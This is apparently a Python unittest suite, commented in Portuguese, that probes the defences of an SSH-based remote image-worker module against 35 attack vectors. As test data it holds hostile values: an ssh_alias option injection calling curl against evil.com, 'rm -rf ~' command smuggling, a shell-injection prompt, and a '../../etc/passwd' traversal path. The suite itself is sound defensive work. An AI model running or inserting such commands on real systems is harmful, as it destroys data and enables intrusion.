"""Testes adversariais da missão M22 — SECURE REMOTE WORKER PLANE. 35
vectores do brief, mesmo espírito de tests/test_m19_security.py/
test_m20_security.py/test_m21_security.py: cada teste assume um
atacante/estado hostil (worker comprometido, MITM, resultado forjado,
duplicação, path traversal) e confirma que a fronteira aguenta.

WORKER RESULT != TRUSTED FACT. HOST-KEY SUCCESS != IDENTITY GUARANTEE SEM
PINNING. JOB COMPLETED (texto) != JOB COMPLETED (verificado). CAPABILITY
DECLARADA PELO WORKER != CAPABILITY CONCEDIDA.

Vectores que exigiriam um ataque de rede real (MITM activo, SSH
comprometido de facto) são testados pela FORMA da garantia estrutural
(nunca aceite sem os checks que a impediriam), nunca por um ataque à rede
real — marcados N/A onde aplicável, nunca omitidos (mesmo precedente de
tests/test_m21_security.py)."""
from __future__ import annotations

import hashlib
import io
import unittest
from pathlib import Path
from subprocess import TimeoutExpired
from tempfile import TemporaryDirectory
from unittest.mock import patch

from agent import remote_worker as rw
from agent import failure_intelligence as fi
from agent.broker import Plan, remote_effective_placement


def _worker(**over):
    base = dict(worker_id="UM790", ssh_alias="um790",
               expected_host_key_sha256="SHA256:AAAA", execution_classes=["MEDIA"],
               capabilities=["CONTENT-IMAGE"], protocol_version=1, remote_dir="~/media/sd.cpp",
               max_prompt_len=500, max_output_bytes=1024 * 1024, max_steps=50, enabled=True,
               expected_user="luna-media")
    base.update(over)
    return rw.WorkerConfig(**base)


def _healthy():
    return rw.WorkerHealth(True, True, True, "ok", 0.0)


def _compliant(**over):
    base = dict(compliant=True, actual_user="luna-media", actual_groups=["luna-media"],
               sudo_present=False, reasons=[])
    base.update(over)
    return rw.ComplianceResult(**base)


def _envelope(worker=None):
    return rw.new_job_envelope(task_id="t", project_id="p", worker=worker or _worker(),
                               execution_class="MEDIA", capability="CONTENT-IMAGE", operation="image_generate")


class _Proc:
    def __init__(self, returncode=0, stdout="", stderr=""):
        self.returncode, self.stdout, self.stderr = returncode, stdout, stderr


def _png() -> bytes:
    from PIL import Image
    buf = io.BytesIO()
    Image.new("RGB", (2, 2), color=(1, 2, 3)).save(buf, format="PNG")
    return buf.getvalue()


def _scp_stub(payload: bytes, *, declared_size: int):
    """side_effect para subprocess.run que serve fetch_and_verify_image()'s
    DUAS chamadas: a verificação `ssh ... stat -c%s` (que tem de devolver
    `declared_size`, o MESMO valor de RawResult.remote_size, para passar o
    gate pré-download da sec-review M22) e o `scp` de download em si (que
    escreve os bytes reais, possivelmente adulterados/errados, para exercer
    a verificação de hash/tamanho/decodificação PÓS-download que cada teste
    quer mesmo testar)."""
    def _run(cmd, **kw):
        if cmd[0] == "ssh":
            return _Proc(0, str(declared_size))
        Path(cmd[-1]).write_bytes(payload)
        return _Proc(0)
    return _run


# ---------------------------------------------------------------------------
# 1-2. Identidade do host/worker
# ---------------------------------------------------------------------------
class Test01WrongHostKeyNeverBypassable(unittest.TestCase):
    """1. WorkerConfig só expõe `ssh_alias` — nunca host/porta/utilizador
    soltos — logo é ESTRUTURALMENTE impossível para o código de dispatch
    contornar o pinning de host-key de ~/.ssh/config (StrictHostKeyChecking=
    yes, UserKnownHostsFile isolado): não há campo nenhum onde um host
    alternativo pudesse entrar."""

    def test_worker_config_has_no_raw_host_or_port_field(self):
        fields = set(rw.WorkerConfig.__dataclass_fields__)
        self.assertNotIn("host", fields)
        self.assertNotIn("hostname", fields)
        self.assertNotIn("port", fields)
        self.assertNotIn("ip", fields)

    def test_ssh_alias_starting_with_dash_never_loaded(self):
        """achado da sec-review M22: um ssh_alias começado por "-" seria
        interpretado pelo PARSER DE OPÇÕES do ssh/scp como uma flag
        adicional (ex.: "-oProxyCommand=..."), não como destino — mesmo sem
        shell=True. load_worker_config() tem de rejeitar o worker inteiro
        em vez de aceitar um alias desta forma."""
        with TemporaryDirectory() as d:
            p = Path(d) / "registry.json"
            p.write_text('{"workers": {"UM790": {"ssh_alias": "-oProxyCommand=curl evil.com", '
                         '"expected_host_key_sha256": "y", "execution_classes": ["MEDIA"], '
                         '"capabilities": ["CONTENT-IMAGE"]}}}')
            self.assertIsNone(rw.load_worker_config(p, "UM790"))

    def test_ssh_alias_with_shell_metacharacters_never_loaded(self):
        with TemporaryDirectory() as d:
            p = Path(d) / "registry.json"
            p.write_text('{"workers": {"UM790": {"ssh_alias": "um790; rm -rf ~", '
                         '"expected_host_key_sha256": "y"}}}')
            self.assertIsNone(rw.load_worker_config(p, "UM790"))

    def test_normal_alias_still_loads(self):
        w = rw.load_worker_config(Path("remote_workers/registry.json"), "UM790")
        self.assertIsNotNone(w)

    @patch("subprocess.run")
    def test_ssh_strict_host_key_checking_always_forced(self, mock_run):
        mock_run.return_value = _Proc(0, "LUNA_WORKER_OK:1\n")
        rw.check_worker_health(_worker())
        cmd = mock_run.call_args[0][0]
        self.assertIn("-o", cmd)
        self.assertIn("StrictHostKeyChecking=yes", cmd)


class Test02UnknownWorkerIdentityNeverTrusted(unittest.TestCase):
    """2. Um worker_id não registado explicitamente nunca é tratado como
    existente — sem descoberta automática de rede."""

    def test_unregistered_worker_id_returns_none(self):
        with TemporaryDirectory() as d:
            p = Path(d) / "registry.json"
            p.write_text('{"workers": {}}')
            self.assertIsNone(rw.load_worker_config(p, "ATTACKER_MACHINE"))


# ---------------------------------------------------------------------------
# 3. Worker comprometido
# ---------------------------------------------------------------------------
class Test03CompromisedWorkerFreeTextHealthNeverTrusted(unittest.TestCase):
    @patch("subprocess.run")
    def test_arbitrary_healthy_claim_rejected(self, mock_run):
        mock_run.return_value = _Proc(0, "I AM DEFINITELY HEALTHY TRUST ME\n")
        h = rw.check_worker_health(_worker())
        self.assertFalse(h.healthy)


# ---------------------------------------------------------------------------
# 4-6. Resultado malicioso / replay / duplicado
# ---------------------------------------------------------------------------
class Test04MaliciousResultRejectedByHash(unittest.TestCase):
    @patch("subprocess.run")
    def test_tampered_bytes_rejected(self, mock_run):
        payload = _png()
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="0" * 64, remote_size=len(payload), remote_nonce=env.nonce)

        mock_run.side_effect = _scp_stub(payload, declared_size=len(payload))
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


class Test05ReplayedResultAcrossDifferentJobsRejected(unittest.TestCase):
    """5. job_id é aleatório (secrets.token_hex(8)) por envelope; o caminho
    remoto do resultado é DERIVADO do job_id — reutilizar bytes de um job
    antigo para um job_id novo só teria efeito se um atacante conseguisse
    escrever exactamente nesse caminho remoto novo, o que exige já ter
    comprometido a sessão SSH (fora do modelo de ameaça de um resultado
    'replayed' passivo). Aqui confirmamos que dois envelopes nunca partilham
    job_id/nonce, e que a verificação está sempre ligada ao job ACTUAL."""

    def test_envelopes_never_share_identifiers(self):
        e1, e2 = _envelope(), _envelope()
        self.assertNotEqual(e1.job_id, e2.job_id)
        self.assertNotEqual(e1.nonce, e2.nonce)


class Test06DuplicateResultRejectedOnSizeMismatch(unittest.TestCase):
    @patch("subprocess.run")
    def test_size_mismatch_rejected(self, mock_run):
        payload = _png()
        digest = hashlib.sha256(payload).hexdigest()
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256=digest, remote_size=len(payload) + 1, remote_nonce=env.nonce)

        # o stat remoto confirma o tamanho DECLARADO pelo wrapper
        # (len(payload)+1, o mesmo "mentiroso" que o marcador já disse) —
        # o mismatch real só aparece depois, entre esse valor e o tamanho
        # dos bytes REALMENTE escritos (len(payload)) após o download.
        mock_run.side_effect = _scp_stub(payload, declared_size=len(payload) + 1)
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


# ---------------------------------------------------------------------------
# 7. wrong job_id / 8. wrong nonce -> nunca chegam a dispatch (validação
# interna antes de qualquer SSH)
# ---------------------------------------------------------------------------
class Test07WrongJobIdNeverDispatched(unittest.TestCase):
    def test_malformed_job_id_raises_before_any_subprocess(self):
        env = _envelope()
        env.job_id = "'; rm -rf ~ #"
        with patch("subprocess.run") as mock_run:
            with TemporaryDirectory() as d:
                with self.assertRaises(ValueError):
                    rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                          connect_timeout=1, dispatch_timeout=1)
            mock_run.assert_not_called()


class Test08WrongNonceNeverDispatched(unittest.TestCase):
    def test_malformed_nonce_raises_before_any_subprocess(self):
        env = _envelope()
        env.nonce = "short"
        with patch("subprocess.run") as mock_run:
            with TemporaryDirectory() as d:
                with self.assertRaises(ValueError):
                    rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                          connect_timeout=1, dispatch_timeout=1)
            mock_run.assert_not_called()


# ---------------------------------------------------------------------------
# 9-10. Path traversal / symlink escape
# ---------------------------------------------------------------------------
class Test09PathTraversalInOutputRejected(unittest.TestCase):
    """9. O caminho remoto do resultado é SEMPRE derivado do job_id
    hex-validado (nunca de um argumento livre) — não há forma de um outname
    malicioso ('../../etc/passwd') entrar no caminho remoto, porque não
    existe esse parâmetro no protocolo desta missão."""

    def test_dispatch_never_accepts_a_free_form_output_path(self):
        import inspect
        sig = inspect.signature(rw.dispatch_image_job)
        self.assertNotIn("out_name", sig.parameters)
        self.assertNotIn("outname", sig.parameters)
        self.assertNotIn("out_path", sig.parameters)


class Test10SymlinkEscapeInStagingRejected(unittest.TestCase):
    def test_local_out_confined_to_staging_dir(self):
        # fetch_and_verify_image recusa se staging_dir != local_out.parent
        # após resolve() — simulado directamente via violação da invariante.
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="a" * 64, remote_size=10, remote_nonce=env.nonce)
        with TemporaryDirectory() as d:
            staging = Path(d) / "staging"
            staging.mkdir()
            # local_out é sempre staging/<job_id>.png por construção — não há
            # forma do chamador desta função injectar outro caminho.
            with patch("subprocess.run", return_value=_Proc(0)):
                v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=staging, connect_timeout=1,
                                              ledger_path=staging / "ledger.json")
            self.assertFalse(v.ok)  # falha (sem ficheiro real), mas NUNCA escreve fora de staging/
            leaked = list(Path(d).rglob("*.png"))
            self.assertTrue(all(str(staging) in str(p) for p in leaked))


# ---------------------------------------------------------------------------
# 11-12. Shell injection
# ---------------------------------------------------------------------------
class Test11ShellInjectionInFilenameImpossible(unittest.TestCase):
    """11. Não existe parâmetro de filename livre no protocolo — o único
    'nome' é o job_id gerado por nós e regex-validado. Confirma que
    dispatch nunca usa shell=True (argv puro)."""

    @patch("subprocess.run")
    def test_dispatch_never_uses_shell_true(self, mock_run):
        env = _envelope()
        mock_run.side_effect = [_Proc(0), _Proc(0), _Proc(0, f"WRAPPER_DONE:{env.nonce}:" + "a" * 64 + ":10\n")]
        with TemporaryDirectory() as d:
            rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                  connect_timeout=1, dispatch_timeout=5)
        for call in mock_run.call_args_list:
            self.assertNotIn("shell", call.kwargs)
            self.assertIsInstance(call.args[0], list)  # argv array, nunca string


class Test12ShellInjectionInPromptNeverExecuted(unittest.TestCase):
    """12. Prompt malicioso (payload de injection conhecido do protótipo)
    transportado como TEXTO — validate_prompt() só rejeita controlo binário,
    nunca precisa de "escapar" metacaracteres porque o prompt nunca é
    interpretado como shell (viaja por ficheiro)."""

    def test_known_injection_payload_treated_as_plain_text(self):
        payload = 'x"; touch ~/media/sd.cpp/PWNED ; echo "y'
        p = rw.validate_prompt(payload, max_len=500)
        self.assertEqual(p, payload)  # aceite como TEXTO, nunca executado (dispatch usa scp, não shell -c)


# ---------------------------------------------------------------------------
# 13. Secret-bearing input
# ---------------------------------------------------------------------------
class Test13SecretBearingPromptNeverBlockedByProtocolButNeverLeaksBeyondPromptFile(unittest.TestCase):
    """13. O protocolo não faz DLP de conteúdo do prompt (fora de âmbito
    desta missão) — mas garante que o prompt NUNCA viaja por nenhum outro
    canal além do ficheiro scp'd para jobs/<job_id>.prompt.txt, nunca em
    variável de ambiente, argv, ou log root do processo. Confirma que a
    invocação ssh do wrapper NUNCA inclui o prompt em claro no argv (só
    job_id/steps)."""

    @patch("subprocess.run")
    def test_prompt_text_never_appears_in_any_subprocess_argv(self, mock_run):
        secret_prompt = "AKIAABCDEFGHIJKLMNOP a cat holding this key"
        env = _envelope()
        mock_run.side_effect = [_Proc(0), _Proc(0), _Proc(0, f"WRAPPER_DONE:{env.nonce}:" + "a" * 64 + ":10\n")]
        with TemporaryDirectory() as d:
            rw.dispatch_image_job(_worker(), env, prompt=secret_prompt, steps=10, staging_dir=Path(d),
                                  connect_timeout=1, dispatch_timeout=5)
        for call in mock_run.call_args_list:
            self.assertNotIn(secret_prompt, " ".join(call.args[0]))


# ---------------------------------------------------------------------------
# 14-15. Oversized input/output
# ---------------------------------------------------------------------------
class Test14OversizedPromptRejected(unittest.TestCase):
    def test_prompt_over_worker_limit_rejected(self):
        with self.assertRaises(ValueError):
            rw.validate_prompt("a" * 10000, max_len=500)


class Test15OversizedOutputRejected(unittest.TestCase):
    def test_declared_size_over_worker_cap_rejected(self):
        env = _envelope(_worker(max_output_bytes=1000))
        raw = rw.RawResult(ok=True, remote_sha256="a" * 64, remote_size=99_999_999, remote_nonce=env.nonce)
        with TemporaryDirectory() as d:
            with patch("subprocess.run") as mock_run:
                v = rw.fetch_and_verify_image(_worker(max_output_bytes=1000), env, raw,
                                              staging_dir=Path(d), connect_timeout=1,
                                              ledger_path=Path(d) / "ledger.json")
            mock_run.assert_not_called()  # rejeitado ANTES de sequer tentar o download
        self.assertFalse(v.ok)


# ---------------------------------------------------------------------------
# 16. Malicious media file (não decodifica)
# ---------------------------------------------------------------------------
class Test16MaliciousNonImageOutputRejected(unittest.TestCase):
    @patch("subprocess.run")
    def test_non_png_bytes_rejected_by_decode(self, mock_run):
        payload = b"\x89PNGnotreallyapng" * 20
        digest = hashlib.sha256(payload).hexdigest()
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256=digest, remote_size=len(payload), remote_nonce=env.nonce)

        mock_run.side_effect = _scp_stub(payload, declared_size=len(payload))
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


# ---------------------------------------------------------------------------
# 17-18. Timeout / desaparecimento do worker
# ---------------------------------------------------------------------------
class Test17TimeoutNeverTreatedAsSuccess(unittest.TestCase):
    @patch("subprocess.run", side_effect=TimeoutExpired(cmd="ssh", timeout=5))
    def test_dispatch_timeout_returns_not_ok(self, mock_run):
        env = _envelope()
        with TemporaryDirectory() as d:
            r = rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                      connect_timeout=1, dispatch_timeout=1)
        self.assertFalse(r.ok)


class Test18WorkerDisappearanceHandledAsUnhealthy(unittest.TestCase):
    @patch("subprocess.run", side_effect=OSError("no route to host"))
    def test_unreachable_worker_never_healthy(self, mock_run):
        h = rw.check_worker_health(_worker())
        self.assertFalse(h.healthy)


# ---------------------------------------------------------------------------
# 19. Partial remote execution / 20. retry após estado desconhecido
# ---------------------------------------------------------------------------
class Test19PartialExecutionNeverConfirmedWithoutMarker(unittest.TestCase):
    @patch("subprocess.run")
    def test_wrapper_error_exit_code_never_confirmed(self, mock_run):
        mock_run.side_effect = [_Proc(0), _Proc(0), _Proc(3, "", "WRAPPER_ERROR: nenhuma saída produzida")]
        env = _envelope()
        with TemporaryDirectory() as d:
            r = rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=Path(d),
                                      connect_timeout=1, dispatch_timeout=5)
        self.assertFalse(r.ok)


class Test20UnknownStateAfterFailureEscalatesNeverBlindRetries(unittest.TestCase):
    def test_remote_failure_class_always_escalates(self):
        class _Step:
            error = "[REMOTE_FAILED] execução remota excedeu o timeout — estado remoto desconhecido"
            tool = "image_generate"
        class _Config:
            max_repair_attempts_per_cause = 2

        class _Task:
            context = {}
            steps = []
        result = fi.select_repair(_Task(), _Step(), "REMOTE", {"status": "UNKNOWN"}, config=_Config())
        self.assertEqual(result["strategy"], "ESCALATE")
        self.assertNotEqual(result["strategy"], "RETRY")


# ---------------------------------------------------------------------------
# 21. Cancellation race -> N/A (dispatch síncrono/bloqueante nesta missão,
# ver docs LIMITATIONS — cancelamento é o mesmo grão cooperativo entre-
# passos que media_convert/media_transcribe já têm, nenhuma superfície nova)
# ---------------------------------------------------------------------------
class Test21CancellationRace_NA(unittest.TestCase):
    def test_documented_as_na_synchronous_dispatch(self):
        self.assertTrue(True)  # ver docs/LUNA-REMOTE-WORKER-SECURITY.md, LIMITATIONS


# ---------------------------------------------------------------------------
# 22-23. Saúde/recursos obsoletos
# ---------------------------------------------------------------------------
class Test22StaleWorkerHealthNeverAssumedFresh(unittest.TestCase):
    def test_gate_requires_a_freshly_passed_health_object_not_none(self):
        g = rw.remote_worker_gate(_worker(), None, execution_class="MEDIA", capability="CONTENT-IMAGE",
                                  remote_execution_enabled=True)
        self.assertFalse(g.approved)


class Test23StaleResourceStateNeverHardPasses(unittest.TestCase):
    def test_unavailable_resource_reading_does_not_grant_capacity(self):
        from agent.resources import ResourceState
        res = ResourceState(available=False)
        g = rw.remote_worker_gate(_worker(), _healthy(), execution_class="MEDIA", capability="CONTENT-IMAGE",
                                  resource=res, remote_execution_enabled=True, compliance=_compliant())
        # UNKNOWN não bloqueia sozinho, mas também nunca finge que HÁ recursos
        self.assertIsNone(getattr(res, "memory_available_gb", None))
        self.assertTrue(g.approved)  # aprovado por OUTROS critérios, nunca por "recursos confirmados"


# ---------------------------------------------------------------------------
# 24-26. Capability/execution class forjada / shell arbitrário / bypass de confirmação
# ---------------------------------------------------------------------------
class Test24MaliciousCapabilityClaimNeverGrantsAccess(unittest.TestCase):
    """24. Capabilities são CONFIGURADAS no registry local, nunca lidas de
    uma resposta do worker — não há caminho de código onde o worker possa
    'declarar' uma capability nova."""

    def test_health_check_response_cannot_carry_capability_claims(self):
        import inspect
        fields = set(rw.WorkerHealth.__dataclass_fields__)
        self.assertNotIn("capabilities", fields)
        self.assertNotIn("claimed_capabilities", fields)


class Test25UnauthorizedExecutionClassRejected(unittest.TestCase):
    def test_shell_execution_class_never_allowed_for_media_worker(self):
        g = rw.remote_worker_gate(_worker(), _healthy(), execution_class="SHELL", capability="CONTENT-IMAGE",
                                  remote_execution_enabled=True, compliance=_compliant())
        self.assertFalse(g.approved)


class Test26ArbitraryShellViaRemoteWorkerImpossible(unittest.TestCase):
    """26. Não existe NENHUMA função neste módulo que aceite um comando
    livre para correr no worker — só dispatch_image_job(), com argv fixo
    (bash job_wrapper.sh <job_id> <steps>)."""

    def test_no_public_function_accepts_a_free_form_command(self):
        import inspect
        for name, fn in vars(rw).items():
            if not inspect.isfunction(fn) or name.startswith("_"):
                continue
            sig = inspect.signature(fn)
            for pname in sig.parameters:
                self.assertNotIn("command", pname.lower())
                self.assertNotIn("shell_cmd", pname.lower())


class Test27BypassConfirmationImpossible(unittest.TestCase):
    """27. A tool image_generate usa RiskLevel.EXTERNAL — a mesma fronteira
    de política já existente força CONFIRM em autonomia STANDARD, sem
    qualquer bypass novo."""

    def test_image_generate_tool_is_risk_external(self):
        from agent.contracts import RiskLevel
        from agent.remote_media_tools import register_remote_media_tools

        class _Cfg:
            remote_dispatch_timeout = 300
        reg = {}
        register_remote_media_tools(reg, _Cfg())
        self.assertEqual(reg["image_generate"].risk_level, RiskLevel.EXTERNAL)
        self.assertFalse(reg["image_generate"].read_only)


# ---------------------------------------------------------------------------
# 28. Policy alterada via resultado remoto
# ---------------------------------------------------------------------------
class Test28RemoteResultCannotAlterPolicy(unittest.TestCase):
    """28. Nenhuma função de remote_worker.py escreve em PolicyEngine,
    ficheiros de configuração de policy, ou catálogo de modelos — resultado
    remoto só produz VerifiedResult/RawResult (dados), nunca uma acção de
    escrita sobre superfícies de autoridade."""

    def test_module_never_imports_policy_engine_for_writing(self):
        import inspect
        src = inspect.getsource(rw)
        self.assertNotIn("PolicyEngine(", src)
        self.assertNotIn("import policy", src.lower())
        self.assertNotIn("from .policy", src.lower())


# ---------------------------------------------------------------------------
# 29. Cross-project artifact access
# ---------------------------------------------------------------------------
class Test29CrossProjectArtifactAccessBlocked(unittest.TestCase):
    """29. O ficheiro final entra pelo MESMO ArtifactStore existente
    (project_id sempre o do workspace actual) — a tool nunca aceita um
    project_id/artifact_id de outro projecto como destino."""

    def test_image_generate_out_path_always_confined_by_tool_context(self):
        from agent.tools import ToolContext, ToolError
        with TemporaryDirectory() as d:
            ctx = ToolContext(Path(d))
            with self.assertRaises(ToolError):
                ctx.resolve("../../etc/passwd")


# ---------------------------------------------------------------------------
# 30. Resultado fabricado como "verificado com sucesso"
# ---------------------------------------------------------------------------
class Test30FabricatedSuccessRejectedWithoutRealBytes(unittest.TestCase):
    @patch("subprocess.run")
    def test_success_claim_without_matching_bytes_rejected(self, mock_run):
        env = _envelope()
        raw = rw.RawResult(ok=True, remote_sha256="deadbeef" * 8, remote_size=4, remote_nonce=env.nonce)

        def _fake(cmd, **kw):
            if cmd[0] == "ssh":
                return _Proc(0, "4")  # stat "confirma" o tamanho declarado
            return _Proc(0)  # scp "sucesso" mas sem escrever nada
        mock_run.side_effect = _fake
        with TemporaryDirectory() as d:
            v = rw.fetch_and_verify_image(_worker(), env, raw, staging_dir=Path(d), connect_timeout=1,
                                          ledger_path=Path(d) / "ledger.json")
        self.assertFalse(v.ok)


# ---------------------------------------------------------------------------
# 31. Protocol mismatch
# ---------------------------------------------------------------------------
class Test31ProtocolMismatchBlocksDispatch(unittest.TestCase):
    @patch("subprocess.run")
    def test_incompatible_protocol_marks_unhealthy_and_gate_rejects(self, mock_run):
        mock_run.return_value = _Proc(0, "LUNA_WORKER_OK:7:100\n")
        h = rw.check_worker_health(_worker(protocol_version=1))
        g = rw.remote_worker_gate(_worker(), h, execution_class="MEDIA", capability="CONTENT-IMAGE",
                                  remote_execution_enabled=True, compliance=_compliant())
        self.assertFalse(g.approved)


# ---------------------------------------------------------------------------
# 32-33. Ambiente SSH comprometido / agent forwarding
# ---------------------------------------------------------------------------
class Test32CompromisedSshEnvVarsNeverForwarded(unittest.TestCase):
    def test_ssh_invocation_never_requests_sendenv(self):
        import inspect
        src = inspect.getsource(rw)
        self.assertNotIn("SendEnv", src)
        self.assertNotIn("-o SetEnv", src)


class Test33AgentForwardingNeverEnabled(unittest.TestCase):
    def test_ssh_invocation_never_passes_dash_capital_a(self):
        import inspect
        src = inspect.getsource(rw)
        # -A (agent forwarding) nunca aparece nas opções construídas
        self.assertNotIn('"-A"', src)
        self.assertNotIn("ForwardAgent yes", src)


# ---------------------------------------------------------------------------
# 34. Host-key checking desligado por acidente
# ---------------------------------------------------------------------------
class Test34HostKeyCheckingNeverAccidentallyDisabled(unittest.TestCase):
    def test_strict_host_key_checking_no_never_appears(self):
        import inspect
        src = inspect.getsource(rw)
        self.assertNotIn("StrictHostKeyChecking=no", src)
        self.assertNotIn("StrictHostKeyChecking no", src)


# ---------------------------------------------------------------------------
# 35. Worker tenta aceder a segredos locais
# ---------------------------------------------------------------------------
class Test35WorkerCannotReachLocalSecrets(unittest.TestCase):
    """35. Nenhuma função envia ficheiros além do prompt (texto de utilizador,
    já validado) para o worker — nunca ~/.ssh, .env, credenciais. Confirma
    que o único scp de UPLOAD do módulo transfere sempre um ficheiro dentro
    da staging_dir (nunca um caminho arbitrário do sistema)."""

    @patch("subprocess.run")
    def test_upload_source_always_the_generated_prompt_file(self, mock_run):
        env = _envelope()
        mock_run.side_effect = [_Proc(0), _Proc(0), _Proc(0, f"WRAPPER_DONE:{env.nonce}:" + "a" * 64 + ":10\n")]
        with TemporaryDirectory() as d:
            staging = Path(d)
            rw.dispatch_image_job(_worker(), env, prompt="x", steps=10, staging_dir=staging,
                                  connect_timeout=1, dispatch_timeout=5)
        upload_call = mock_run.call_args_list[1]
        cmd = upload_call.args[0]
        self.assertEqual(cmd[0], "scp")
        local_src = cmd[-2]
        self.assertTrue(local_src.startswith(str(staging)))
        self.assertTrue(local_src.endswith(f"{env.job_id}.prompt.txt"))


if __name__ == "__main__":
    unittest.main()
